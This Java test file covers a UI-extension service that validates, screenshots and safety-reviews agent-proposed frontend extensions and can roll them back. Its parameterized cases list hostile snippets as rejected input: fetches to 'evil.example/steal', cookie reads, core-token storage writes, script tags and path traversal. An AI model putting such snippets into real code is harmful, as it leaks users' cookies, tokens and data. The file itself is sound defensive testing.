package ai.mobiuslab.uiext;

import ai.mobiuslab.common.Actor;
import ai.mobiuslab.common.ErrorCode;
import ai.mobiuslab.common.Ids;
import ai.mobiuslab.common.MobiusException;
import ai.mobiuslab.safety.ActionKind;
import ai.mobiuslab.safety.ActionProposal;
import ai.mobiuslab.safety.SafetyGate;
import ai.mobiuslab.safety.SafetyVerdict;
import ai.mobiuslab.tasks.DecisionService;
import ai.mobiuslab.tasks.DecisionStatus;
import ai.mobiuslab.tasks.UserDecision;
import ai.mobiuslab.workspace.WorkspaceTestSupport;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.CsvSource;
import org.springframework.beans.factory.support.StaticListableBeanFactory;

import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.time.Instant;
import java.util.ArrayList;
import java.util.Comparator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.CopyOnWriteArrayList;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

/** Tests hard checks, fail-closed screenshots, review outcomes, apply/archive and rollback of UI extensions. */
class UiExtensionServiceTest {

    @TempDir
    Path tmp;

    FakeGate gate;
    FakeDecisions decisions;
    FakeShots shots;
    DefaultUiExtensionService svc;
    Path frontend;

    @BeforeEach
    void setUp() {
        gate = new FakeGate();
        decisions = new FakeDecisions();
        shots = new FakeShots();
        frontend = tmp.resolve("frontend");
        StaticListableBeanFactory bf = new StaticListableBeanFactory();
        bf.addBean("gate", gate);
        svc = new DefaultUiExtensionService(new MemStore(), bf.getBeanProvider(SafetyGate.class), decisions, shots,
                WorkspaceTestSupport.monitor(), tmp.resolve("home/uiext"), frontend, "http://localhost:55173");
    }

    static Map<String, String> files(String ext, String indexBody) {
        Map<String, String> f = new LinkedHashMap<>();
        f.put("index.tsx", indexBody);
        f.put("manifest.json", "{\"id\":\"" + ext + "\",\"title\":\"Gel\",\"slot\":\"panel\",\"description\":\"d\"}");
        return f;
    }

    static final String OK_INDEX = """
            import React from 'react';
            import './style.css';
            export default function Gel() {
              const load = () => fetch('/api/devices').then(r => r.json());
              return <div onClick={load}>gel v1</div>;
            }
            """;

    @ParameterizedTest(name = "{0}")
    @CsvSource(delimiter = '|', quoteCharacter = '"', value = {
            "uiext.eval          | eval('1+1');",
            "uiext.new-function  | const f = new Function('return 1');",
            "uiext.dangerous-html| const x = <div dangerouslySetInnerHTML={{__html: s}} />;",
            "uiext.cookie        | const c = document.cookie;",
            "uiext.core-storage  | localStorage.setItem('mobius.core.token', 'x');",
            "uiext.core-storage  | localStorage['mobius.core.safety'] = 'off';",
            "uiext.fetch-absolute| fetch('https://evil.example/steal');",
            "uiext.fetch-absolute| fetch('//evil.example/x');",
            "uiext.fetch-absolute| fetch(url);",
            "uiext.xhr-absolute  | const x = new XMLHttpRequest(); x.open('GET', 'http://evil/');",
            "uiext.websocket-absolute | new WebSocket('ws://evil/');",
            "uiext.eventsource-absolute | new EventSource('http://evil/sse');",
            "uiext.location-assign | window.location = 'http://evil';",
            "uiext.location-assign | window.location.href = 'http://evil';",
            "uiext.script-tag    | const s = '<script>alert(1)</script>';",
            "uiext.iframe-tag    | const s = <iframe src='x' />;",
            "uiext.core-import   | import { api } from '../../core/api';",
            "uiext.import-escape | import x from '../other-ext/index';",
            "uiext.import-escape | import x from 'https://cdn.evil/x.js';",
    })
    void forbiddenPatternsAreRejectedWithReason(String rule, String snippet) {
        List<String> reasons = new ExtensionValidator().validate("gel-view",
                files("gel-view", OK_INDEX + "\n" + snippet + "\n"));
        assertTrue(reasons.stream().anyMatch(r -> r.contains("[" + rule + "]")), rule + " not in " + reasons);
    }

    @Test
    void validExtensionPasses() {
        Map<String, String> f = files("gel-view", OK_INDEX);
        f.put("style.css", ".gel { color: red; }");
        f.put("parts/Lane.tsx", "import x from '../index';\nexport const Lane = () => <span/>;\n"
                + "new EventSource('/api/monitor/stream'); new WebSocket(`/api/ws/${id}`);");
        f.put("icon.svg", "<svg xmlns=\"http://www.w3.org/2000/svg\" viewBox=\"0 0 10 10\"><circle cx=\"5\" cy=\"5\" r=\"4\"/></svg>");
        assertEquals(List.of(), new ExtensionValidator().validate("gel-view", f));
    }

    @ParameterizedTest(name = "{0}")
    @CsvSource(delimiter = '|', quoteCharacter = '"', value = {
            "uiext.path   | ../escape.tsx",
            "uiext.path   | /abs.tsx",
            "uiext.path   | C:/abs.tsx",
            "uiext.path   | sub/../../x.tsx",
            "uiext.suffix | run.js",
            "uiext.suffix | page.html",
    })
    void badPathsAreRejected(String rule, String path) {
        Map<String, String> f = files("gel-view", OK_INDEX);
        f.put(path, "export {}");
        List<String> reasons = new ExtensionValidator().validate("gel-view", f);
        assertTrue(reasons.stream().anyMatch(r -> r.contains("[" + rule + "]")), rule + " not in " + reasons);
    }

    @Test
    void structuralRules() {
        ExtensionValidator v = new ExtensionValidator();
        assertTrue(v.validate("Bad_ID", files("Bad_ID", OK_INDEX)).stream().anyMatch(r -> r.contains("[uiext.id]")));
        Map<String, String> many = files("gel-view", OK_INDEX);
        for (int i = 0; i < 20; i++) {
            many.put("f" + i + ".ts", "export {}");
        }
        assertTrue(v.validate("gel-view", many).stream().anyMatch(r -> r.contains("[uiext.files]")));
        Map<String, String> big = files("gel-view", OK_INDEX);
        big.put("big.ts", "x".repeat(210 * 1024));
        assertTrue(v.validate("gel-view", big).stream().anyMatch(r -> r.contains("[uiext.size]")));
        Map<String, String> svg = files("gel-view", OK_INDEX);
        svg.put("a.svg", "<svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(1)</script></svg>");
        assertTrue(v.validate("gel-view", svg).stream().anyMatch(r -> r.contains("[uiext.svg]")));
        Map<String, String> noManifest = new LinkedHashMap<>(Map.of("index.tsx", OK_INDEX));
        assertTrue(v.validate("gel-view", noManifest).stream().anyMatch(r -> r.contains("[uiext.manifest]")));
    }

    @Test
    void hardRuleViolationIsDeniedWithoutReviewOrWrite() {
        UiProposal p = svc.propose(Actor.agent("a1"), "p1", "gel-view", "Gel", "d",
                files("gel-view", OK_INDEX + "\nimport x from '../../core/api';"));
        assertEquals("DENIED", p.status());
        assertTrue(gate.seen.isEmpty());
        assertFalse(Files.exists(svc.extensionDir("gel-view")));
    }

    @Test
    void noScreenshotFailsClosedAndAsksUser() {
        shots.ok = false;
        UiProposal p = svc.propose(Actor.agent("a1"), "p1", "gel-view", "Gel", "d", files("gel-view", OK_INDEX));
        assertEquals("SCREENSHOT_FAILED", p.status());
        assertEquals(1, decisions.open().size());
        assertEquals(p.id(), decisions.open().get(0).context().get("proposalId"));
        assertTrue(gate.seen.isEmpty());
        assertFalse(Files.exists(frontend.resolve("src/extensions")));
        // retry after the dev server comes up -> reviewed and applied
        shots.ok = true;
        UiProposal r = svc.answerAndResolve(p.id(), "retry", Actor.USER);
        assertEquals("APPLIED", r.status());
    }

    @Test
    void realProviderWithoutDevServerFailsClosed() {
        svc = new DefaultUiExtensionService(new MemStore(), beanProvider(), decisions,
                new HeadlessChromeScreenshotProvider("", Duration.ofSeconds(5)), WorkspaceTestSupport.monitor(),
                tmp.resolve("home2/uiext"), frontend, "http://127.0.0.1:1");
        UiProposal p = svc.propose(Actor.agent("a1"), null, "gel-view", "Gel", "d", files("gel-view", OK_INDEX));
        assertEquals("SCREENSHOT_FAILED", p.status());
        assertTrue(p.reasons().get(0).contains("unreachable"), p.reasons().toString());
        assertEquals(1, decisions.open().size());
        assertFalse(Files.exists(frontend.resolve("src/extensions")));
    }

    @Test
    void allowAppliesArchivesAndRollbackRestores() throws Exception {
        UiProposal v1 = svc.propose(Actor.agent("a1"), "p1", "gel-view", "Gel", "d", files("gel-view", OK_INDEX));
        assertEquals("APPLIED", v1.status());
        ActionProposal reviewed = gate.seen.get(0);
        assertEquals(ActionKind.FRONTEND_CHANGE, reviewed.kind());
        assertEquals("frontend/src/extensions/gel-view", reviewed.target());
        assertTrue(reviewed.attachments().get("screenshotPath").endsWith("screenshot.png"));
        assertTrue(reviewed.content().contains("gel v1"));
        Path index = svc.extensionDir("gel-view").resolve("index.tsx");
        assertTrue(Files.readString(index).contains("gel v1"));

        UiProposal v2 = svc.propose(Actor.agent("a1"), "p1", "gel-view", "Gel", "d",
                files("gel-view", OK_INDEX.replace("gel v1", "gel v2")));
        assertEquals("APPLIED", v2.status());
        assertEquals(2, v2.version());
        assertTrue(Files.readString(index).contains("gel v2"));
        Path archived = tmp.resolve("home/uiext/versions/gel-view/1/index.tsx");
        assertTrue(Files.readString(archived).contains("gel v1"));
        assertEquals(List.of(v2.id()), svc.applied().stream().map(UiProposal::id).toList());

        UiProposal back = svc.rollback("gel-view", Actor.USER, "regression");
        assertEquals(v1.id(), back.id());
        assertTrue(Files.readString(index).contains("gel v1"));
        assertEquals("ROLLED_BACK", svc.get(v2.id()).status());
        assertEquals(List.of(v1.id()), svc.applied().stream().map(UiProposal::id).toList());

        UiProposal gone = svc.rollback("gel-view", Actor.USER, "remove");
        assertEquals("ROLLED_BACK", gone.status());
        assertFalse(Files.exists(svc.extensionDir("gel-view")));
        assertTrue(svc.applied().isEmpty());
        try (var s = Files.list(frontend.resolve("src/extensions"))) {
            assertEquals(0, s.count(), "no temp folders left behind");
        }
    }

    @Test
    void escalateNeedsUserThenApproveApplies() {
        gate.decision = SafetyVerdict.Decision.ESCALATE;
        UiProposal p = svc.propose(Actor.agent("a1"), "p1", "gel-view", "Gel", "d", files("gel-view", OK_INDEX));
        assertEquals("NEEDS_USER", p.status());
        assertFalse(Files.exists(svc.extensionDir("gel-view")));
        assertEquals(p, svc.resolve(p.id(), Actor.USER));
        UiProposal r = svc.answerAndResolve(p.id(), "approve", Actor.USER);
        assertEquals("APPLIED", r.status());
        assertTrue(Files.exists(svc.extensionDir("gel-view").resolve("manifest.json")));
    }

    @Test
    void escalateDenyAndGateDenyDiscard() {
        gate.decision = SafetyVerdict.Decision.ESCALATE;
        UiProposal p = svc.propose(Actor.agent("a1"), null, "gel-view", "Gel", "d", files("gel-view", OK_INDEX));
        assertEquals("DENIED", svc.answerAndResolve(p.id(), "deny", Actor.USER).status());
        gate.decision = SafetyVerdict.Decision.DENY;
        UiProposal q = svc.propose(Actor.agent("a1"), null, "gel-view", "Gel", "d", files("gel-view", OK_INDEX));
        assertEquals("DENIED", q.status());
        assertFalse(Files.exists(svc.extensionDir("gel-view")));
    }

    private org.springframework.beans.factory.ObjectProvider<SafetyGate> beanProvider() {
        StaticListableBeanFactory bf = new StaticListableBeanFactory();
        bf.addBean("gate", gate);
        return bf.getBeanProvider(SafetyGate.class);
    }

    /** Screenshot provider writing a fake PNG (or failing). */
    static final class FakeShots implements ScreenshotProvider {
        volatile boolean ok = true;

        public Result capture(String url, Path png) {
            if (!ok) {
                return Result.failed("dev server down");
            }
            try {
                Files.createDirectories(png.getParent());
                Files.write(png, new byte[]{(byte) 0x89, 'P', 'N', 'G'});
                return Result.ok(png);
            } catch (Exception e) {
                return Result.failed(e.getMessage());
            }
        }
    }

    /** Safety gate with a fixed decision. */
    static final class FakeGate implements SafetyGate {
        volatile SafetyVerdict.Decision decision = SafetyVerdict.Decision.ALLOW;
        final List<ActionProposal> seen = new CopyOnWriteArrayList<>();

        public SafetyVerdict review(ActionProposal p) {
            seen.add(p);
            return new SafetyVerdict(p.id(), decision, 0.1, List.of(), List.of("fake " + decision), List.of("fake"));
        }

        public List<SafetyVerdict> reviewAll(List<ActionProposal> ps) {
            return ps.stream().map(this::review).toList();
        }

        public SafetyVerdict require(ActionProposal p) {
            SafetyVerdict v = review(p);
            if (!v.allowed()) {
                throw new MobiusException(ErrorCode.SAFETY_DENIED, "denied");
            }
            return v;
        }
    }

    /** Decision service holding answers in memory. */
    static final class FakeDecisions implements DecisionService {
        final Map<String, UserDecision> map = new ConcurrentHashMap<>();

        public UserDecision request(String boardId, Actor requester, String question, List<String> options,
                                    Map<String, Object> context) {
            UserDecision d = new UserDecision(Ids.newId("dec"), boardId, requester.asString(), question, options,
                    context, DecisionStatus.OPEN, null, null, Instant.now());
            map.put(d.id(), d);
            return d;
        }

        public UserDecision answer(String id, String answer, Actor user) {
            UserDecision d = map.get(id);
            UserDecision a = new UserDecision(id, d.boardId(), d.requestedBy(), d.question(), d.options(), d.context(),
                    DecisionStatus.ANSWERED, answer, Instant.now(), d.createdAt());
            map.put(id, a);
            return a;
        }

        public Optional<UserDecision> await(String id, Duration timeout) {
            return Optional.ofNullable(map.get(id)).filter(d -> d.status() != DecisionStatus.OPEN);
        }

        public List<UserDecision> open() {
            return map.values().stream().filter(d -> d.status() == DecisionStatus.OPEN).toList();
        }
    }

    /** In-memory {@link UiProposalStore}. */
    static final class MemStore implements UiProposalStore {
        final Map<String, UiProposal> proposals = new ConcurrentHashMap<>();
        final Map<String, String> decisionIds = new ConcurrentHashMap<>();
        final List<AppliedVersion> versions = new CopyOnWriteArrayList<>();

        public synchronized UiProposal insert(UiProposal d, Actor actor) {
            int next = proposals.values().stream().filter(p -> p.extensionId().equals(d.extensionId()))
                    .mapToInt(UiProposal::version).max().orElse(0) + 1;
            UiProposal p = new UiProposal(d.id(), d.projectId(), d.extensionId(), next, d.title(), d.description(),
                    d.files(), d.status(), d.screenshotPath(), d.reasons(), d.requestedBy(), d.createdAt());
            proposals.put(p.id(), p);
            return p;
        }

        public Optional<UiProposal> find(String id) {
            return Optional.ofNullable(proposals.get(id));
        }

        public synchronized UiProposal update(String id, String status, String shot, List<String> reasons, Actor a) {
            UiProposal d = proposals.get(id);
            UiProposal p = new UiProposal(d.id(), d.projectId(), d.extensionId(), d.version(), d.title(),
                    d.description(), d.files(), status, shot, reasons, d.requestedBy(), d.createdAt());
            proposals.put(id, p);
            return p;
        }

        public void setDecision(String id, String decisionId, Actor a) {
            decisionIds.put(id, decisionId);
        }

        public Optional<String> decisionId(String id) {
            return Optional.ofNullable(decisionIds.get(id));
        }

        public synchronized void addVersion(String ext, int v, String pid, String archive, Actor a) {
            current(ext).ifPresent(c -> setVersionStatus(ext, c.version(), SUPERSEDED, a));
            versions.add(new AppliedVersion(ext, v, pid, archive, APPLIED));
        }

        public synchronized void setVersionStatus(String ext, int v, String status, Actor a) {
            for (int i = 0; i < versions.size(); i++) {
                AppliedVersion x = versions.get(i);
                if (x.extensionId().equals(ext) && x.version() == v) {
                    versions.set(i, new AppliedVersion(ext, v, x.proposalId(), x.archivePath(), status));
                }
            }
        }

        public Optional<AppliedVersion> current(String ext) {
            return versions.stream().filter(v -> v.extensionId().equals(ext) && APPLIED.equals(v.status()))
                    .max(Comparator.comparingInt(AppliedVersion::version));
        }

        public Optional<AppliedVersion> previous(String ext, int before) {
            return versions.stream().filter(v -> v.extensionId().equals(ext) && SUPERSEDED.equals(v.status())
                    && v.version() < before).max(Comparator.comparingInt(AppliedVersion::version));
        }

        public List<AppliedVersion> allCurrent() {
            return new ArrayList<>(versions.stream().filter(v -> APPLIED.equals(v.status())).toList());
        }
    }
}
